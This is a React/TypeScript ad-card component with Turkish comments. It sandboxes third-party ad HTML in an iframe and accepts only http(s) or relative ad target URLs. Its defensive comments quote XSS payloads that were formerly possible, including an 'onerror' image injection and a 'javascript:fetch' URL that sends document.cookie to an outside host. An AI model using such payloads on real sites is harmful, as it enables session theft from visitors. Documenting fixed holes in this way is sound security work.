"use client";

import { useState } from "react";
import { mediaUrl } from "@/lib/media";
import { useSozluk } from "@/i18n/SozlukBaglami";

/* ══════════════════════════════════════════════════════════════
   REKLAM KARTI

   ⚠ ÇİZİM AYRI DOSYADA.
   `AdSlot` yalnızca veriyi ve yükleme durumunu yönetiyor;
   görünüm burada. İkisi bir aradayken dosya okunmaz hâle
   gelmişti.
   ══════════════════════════════════════════════════════════════ */

export interface Ad {
  id: string;
  advertiser: string | null;
  image_key: string | null;
  image_dark_key: string | null;
  target_url: string | null;
  headline: string | null;
  body: string | null;
  cta_label: string | null;
  embed_html: string | null;
}

export default function AdKart({
  ad, onHazir,
}: {
  ad: Ad;
  /* Görsel yüklendiğinde haber veriyor — iskelet o ana kadar duruyor */
  onHazir?: () => void;
}) {
  /*
   * ┌─ KANCA KOŞULSUZ ÇAĞRILMALI ⚠️ ─────────────────────────────┐
   * │ Bu satır `embed_html` denetiminden SONRAYDI. Gömülü kodlu │
   * │ reklamda erken dönüş oluyor ve kanca çağrılmıyordu;       │
   * │ React'in kural ihlali derlemeyi kırdı.                     │
   * │                                                              │
   * │ Görsel yoksa baştan "hazır" sayılıyor.                     │
   * └──────────────────────────────────────────────────────────────┘
   */
  const [yuklendi, setYuklendi] = useState(!ad.image_key);
  /* Kancalar gibi, erken dönüşten ÖNCE: gömülü reklam dalı da sözlüğü kullanıyor */
  const d = useSozluk();
  /*
   * ⚠ GÖMÜLÜ KOD AYRI ELE ALINIYOR.
   * Dış reklam ağları kendi HTML'ini veriyor; kart düzenine
   * sokmak çizimi bozuyordu.
   *
   * ┌─ ARTIK KUM HAVUZUNDA 🔒 ───────────────────────────────────┐
   * │ Bu HTML `dangerouslySetInnerHTML` ile SİTENİN KÖKENİNDE    │
   * │ çalışıyordu. Yazma yetkisi `reklam` rolünde; o rol         │
   * │ bilerek düşük güvenli — tek işi reklam yönetmek. Yani      │
   * │ ele geçen ya da kötü niyetli bir reklam hesabı             │
   * │ `<img src=x onerror=…>` yazarak HER ziyaretçinin — admin   │
   * │ dâhil — oturumunda kod çalıştırabiliyordu.                 │
   * │                                                              │
   * │ Çözüm reklamı kaldırmak değil, KÖKENDEN ÇIKARMAK:          │
   * │ `srcDoc` ile ayrı bir çerçeveye konuyor ve `sandbox`        │
   * │ `allow-same-origin` İÇERMİYOR. Reklam betiği çalışıyor     │
   * │ (ağlar buna ihtiyaç duyar) ama opak bir kökende: ana       │
   * │ belgeye, çerezlere, `localStorage`a ve oturuma erişemiyor. │
   * │                                                              │
   * │ ⚠ `allow-same-origin` EKLENMEMELİ — eklenirse kum havuzu  │
   * │   anlamını yitirir ve açık geri gelir.                     │
   * └──────────────────────────────────────────────────────────────┘
   */
  if (ad.embed_html) {
    return (
      <div style={{ margin: "var(--g) 0" }}>
        <div className="eyebrow muted" style={{ marginBottom: 6 }}>
          {d.common.ad}
        </div>
        {/*
          32 (G-05): kod AYRI ADRESTEN kendi politikasıyla (bkz. api/reklam-cerceve); srcDoc sitenin nonce'lu
          politikasını devralıp reklamı kırardı. Açılır pencere kum havuzundan kaçamaz (escape kalktı).
        */}
        <iframe
          title={d.common.ad}
          src={`/api/reklam-cerceve/${encodeURIComponent(ad.id)}`}
          sandbox="allow-scripts allow-popups"
          referrerPolicy="no-referrer"
          loading="lazy"
          style={{
            display: "block", width: "100%", border: 0,
            /* Ağlar genelde 250px yüksekliğinde yayın veriyor */
            height: 260, colorScheme: "normal",
          }}
        />
      </div>
    );
  }

  const gorsel = ad.image_key ? mediaUrl(ad.image_key) : null;
  /* Şema denetimi — bkz. dosya sonundaki `guvenliHedef` notu */
  const hedef = guvenliHedef(ad.target_url);


  const ic = (
    <div
      style={{
        border: "1px solid var(--bd)",
        borderRadius: "var(--radius)",
        background: "var(--s1)",
        padding: 14,
        overflow: "hidden",
      }}
    >
      <div className="eyebrow muted" style={{ marginBottom: 8 }}>
        {d.common.ad}{ad.advertiser ? ` · ${ad.advertiser}` : ""}
      </div>

      <div style={{ display: "flex", gap: 12, alignItems: "center" }}>
        {gorsel && (
          <img
            src={gorsel}
            alt={ad.headline ?? d.common.ad}
            /*
             * ⚠ `eager` — İSKELET ZATEN YERİ TUTUYOR.
             * `lazy` ile görsel geç başlıyor ve iskelet gereğinden
             * uzun kalıyordu.
             */
            loading="eager"
            onLoad={() => { setYuklendi(true); onHazir?.(); }}
            /*
             * ⚠ HATA DA "HAZIR" SAYILIYOR.
             * Görsel bozuksa iskelet sonsuza kadar kalırdı.
             */
            onError={() => { setYuklendi(true); onHazir?.(); }}
            style={{
              width: 120, height: 80, objectFit: "cover",
              borderRadius: 10, flexShrink: 0,
              /* Yumuşak geçiş — pat diye belirmesin */
              opacity: yuklendi ? 1 : 0,
              transition: "opacity 320ms ease",
            }}
          />
        )}

        <div style={{ minWidth: 0 }}>
          {ad.headline && (
            <div style={{ fontWeight: 700, marginBottom: 4 }}>
              {ad.headline}
            </div>
          )}
          {ad.body && (
            <div className="muted" style={{ fontSize: 14 }}>
              {ad.body}
            </div>
          )}
          {ad.cta_label && (
            <div
              style={{
                marginTop: 8, fontSize: 13,
                fontWeight: 600, color: "var(--accent)",
              }}
            >
              {ad.cta_label}
            </div>
          )}
        </div>
      </div>
    </div>
  );

  return (
    <div style={{ margin: "var(--g) 0" }}>
      {hedef ? (
        <a
          href={hedef}
          target="_blank"
          /* ⚠ `sponsored` ZORUNLU — arama motorları için */
          rel="noopener noreferrer sponsored"
        >
          {ic}
        </a>
      ) : ic}
    </div>
  );
}

/**
 * Reklam hedefi — YALNIZCA http(s).
 *
 * ┌─ `javascript:` ŞEMASI GEÇİYORDU ⚠️ ────────────────────────┐
 * │ `href={ad.target_url}` değeri veritabanından geliyor ve     │
 * │ şema denetimi yoktu. `reklam` rolündeki bir hesap           │
 * │ `javascript:fetch('https://…?c='+document.cookie)` yazarak  │
 * │ tıklayan her okurda kod çalıştırabiliyordu; `data:` ve      │
 * │ `intent:` de aynı kapıdan geçiyordu.                        │
 * │                                                              │
 * │ Artık adres ayrıştırılıyor ve yalnızca `http`/`https`       │
 * │ kabul ediliyor; gerisi bağlantısız kart olarak çiziliyor.  │
 * └──────────────────────────────────────────────────────────────┘
 */
function guvenliHedef(ham: string | null): string | null {
  if (!ham) return null;
  const y = ham.trim();
  try {
    const u = new URL(y);
    return u.protocol === "https:" || u.protocol === "http:" ? u.toString() : null;
  } catch {
    /* Göreli adres (kendi sitemiz) — tek "/" ile başlamalı */
    return /^\/[^/\\]/.test(y) ? y : null;
  }
}
